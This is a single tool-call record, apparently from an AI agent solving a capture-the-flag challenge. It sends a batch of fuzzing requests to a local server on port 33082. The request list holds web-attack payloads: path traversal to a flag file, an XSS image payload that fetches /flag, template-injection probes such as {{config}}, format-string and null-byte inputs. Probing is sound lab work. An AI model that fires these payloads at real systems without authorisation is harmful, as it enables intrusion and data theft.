# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":40,"timeout":8,"url":"http://127.0.0.1:33082{{params(path)}}","variables":{"path":["/console","/page/../flag","/page%2f..%2fflag","/page?name=flag%00","/page?name=\u003cimg src=x onerror=fetch('/flag')\u003e","/static/../flag","/page?name={{7*7}}","/page?name=${7*7}","/page?name=%s","/page?name=%s%s%s","/page?name=\u003c%=7*7%\u003e","/page?name={{config}}","/page?name=flag\u0026name=flag","/page?name[]=flag","/page?name=flag%20","/page?name=FLAG","/page?name=Flag","/page?name=flag{","/page?name=flag}","/page?name=admin"]}},"identifier":"probe_routes_and_edge"}
```

